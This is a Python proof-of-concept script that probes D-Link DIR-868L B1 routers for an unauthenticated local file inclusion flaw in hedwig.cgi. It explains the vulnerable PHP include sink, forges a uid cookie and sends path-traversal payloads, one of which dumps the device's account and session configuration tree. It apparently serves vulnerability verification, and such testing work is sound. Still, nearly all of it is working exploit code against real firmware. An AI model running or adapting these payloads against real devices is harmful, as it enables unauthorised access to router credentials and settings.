#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Unauthenticated LFI probe for D-Link DIR-868L B1 firmware 2.05WWB02.

Entry point : POST /hedwig.cgi
Sink        : /htdocs/webinc/fatlady.php:20-26
              $target = "/htdocs/phplib/fatlady/".query("service").".php";
              if (isfile($target)==1) dophp("load", $target);

The service element is concatenated into a PHP include path with no ".."
normalisation, no handler whitelist and no directory restriction. The
".php" suffix is appended unconditionally, so only existing PHP files are
reachable. The uid cookie only has to be a syntactically valid XML name;
it is not a session.

The probe is read-only: it includes files and reads their output. It does
not write configuration, create users, or execute attacker-supplied code.
"""

import os
import sys
import time
import urllib.error
import urllib.request
from xml.sax.saxutils import escape

# Documented example address (RFC 5737 TEST-NET-1). Set HEDWIG_TARGET to
# the device under test, e.g. HEDWIG_TARGET=192.0.2.10.
TARGET = os.environ.get("HEDWIG_TARGET", "192.0.2.1")
FAKE_UID = "AAAAAAAA"
BASELINE = "ZZZ_NO_SUCH_FILE_BASELINE"

PROBES = [
    ("../../webinc/getcfg/DEVICE.ACCOUNT.xml",
     "config tree dump (/device/account, /device/session)"),
    ("../../../../etc/events/SENDMAIL",
     "traversal out of /htdocs into /etc"),
    ("../../../../etc/events/NOSUCHFILE",
     "control: non-existent file"),
]

HIT_MARK = "<result>OK</result>"
MISS_MARK = "No implementation for"


def probe(service):
    """Send one hedwig request; return the response body as text."""
    body = ("<postxml><module><service>" + escape(service) +
            "</service></module></postxml>")
    req = urllib.request.Request(
        "http://%s/hedwig.cgi" % TARGET,
        data=body.encode("utf-8"),
        headers={
            "Content-Type": "text/xml",
            "Cookie": "uid=" + FAKE_UID,
        },
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=20) as resp:
        return resp.read().decode("utf-8", "replace")


def classify(text):
    """Return HIT, MISS or UNKNOWN from one response body."""
    if MISS_MARK in text:
        return "MISS"
    if HIT_MARK in text:
        return "HIT"
    return "UNKNOWN"


def main():
    print("hedwig.cgi unauthenticated LFI probe")
    print("target: from HEDWIG_TARGET (not printed)")
    print()

    try:
        baseline = classify(probe(BASELINE))
    except (urllib.error.URLError, OSError) as exc:
        print("[INCONCLUSIVE] request failed: %s" % exc)
        print("exit code: 2")
        return 2

    if baseline != "MISS":
        print("[INCONCLUSIVE] baseline did not return %r" % MISS_MARK)
        print("The module node was not created (invalid uid cookie or "
              "unexpected endpoint).")
        print("exit code: 2")
        return 2

    print("[+] baseline: module node created (%r observed)" % MISS_MARK)
    print()

    verdicts = []
    for service, description in PROBES:
        time.sleep(2)  # keep the management UI responsive
        try:
            text = probe(service)
        except (urllib.error.URLError, OSError) as exc:
            print("[INCONCLUSIVE] %s: request failed: %s"
                  % (description, exc))
            print("exit code: 2")
            return 2
        verdict = classify(text)
        verdicts.append(verdict)
        print("[%s] %s" % (verdict, description))
        print("      service=%s" % service)
        if verdict == "HIT" and "DEVICE.ACCOUNT" in service:
            print("      config tree visible: %s"
                  % ("<device>" in text and "<account>" in text))
        print()

    traversal = verdicts[:2]
    control = verdicts[2]

    if control != "MISS":
        print("[INCONCLUSIVE] control probe did not return %r"
              % MISS_MARK)
        print("exit code: 2")
        return 2

    if traversal == ["HIT", "HIT"]:
        print("[VULNERABLE] unauthenticated traversal and PHP inclusion "
              "confirmed")
        print("exit code: 0")
        return 0

    if traversal == ["MISS", "MISS"]:
        print("[NOT VULNERABLE] traversal probes were rejected; "
              "service value appears filtered")
        print("exit code: 1")
        return 1

    print("[INCONCLUSIVE] mixed probe results; manual review required")
    print("exit code: 2")
    return 2


if __name__ == "__main__":
    sys.exit(main())
